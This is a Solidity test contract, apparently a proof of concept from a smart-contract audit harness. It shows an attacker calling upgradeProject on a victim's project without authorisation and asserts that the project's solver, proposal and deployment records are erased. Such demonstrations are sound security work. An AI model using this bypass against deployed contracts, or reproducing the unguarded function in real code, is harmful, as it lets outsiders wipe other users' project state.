// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_234_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xCAFE);
        address attacker = address(0xB0B);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pid = _createFreshProject(victim);

        vm.prank(attacker);
        bool ok = _bypass(
            "anyoneUpgradeProjectNoActiveRequest",
            address(blueprint),
            abi.encodeWithSignature("upgradeProject(bytes32)", pid)
        );
        assertTrue(ok, "bypass failed: attacker could not call upgradeProject");

        (address solver, bytes32 proposalID, bytes32[] memory depIDs) = blueprint.getProjectInfo(pid);
        assertEq(solver, address(0), "solver not reset");
        assertEq(proposalID, bytes32(0), "proposalID not reset");
        assertEq(depIDs.length, 0, "deployment list not empty");
    }

    function _createFreshProject(address victim) private returns (bytes32 pid) {
        vm.prank(victim);
        pid = blueprint.createProjectID();
    }
}
